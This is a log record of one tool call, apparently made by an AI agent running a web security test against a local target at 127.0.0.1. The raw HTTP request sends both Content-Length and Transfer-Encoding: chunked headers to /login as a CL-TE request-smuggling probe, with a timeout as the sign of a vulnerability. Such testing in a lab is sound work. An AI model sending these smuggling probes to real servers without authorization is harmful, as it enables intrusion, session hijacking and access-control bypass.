# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, timeout indicates CL-TE smuggling","directly_call_identifier":"cl_te_probe_login","directly_call_tool_name":"send_http_request_packet","directly_call_tool_params":{"https":"no","packet":"\u003c|TOOL_PARAM_packet_[current-nonce]|\u003e\nPOST /login HTTP/1.1\nHost: 127.0.0.1:32859\nContent-Length: 4\nTransfer-Encoding: chunked\n\n1\nA\n\u003c|TOOL_PARAM_packet_END_[current-nonce]|\u003e","redirect-times":0,"timeout-seconds":8}}
```

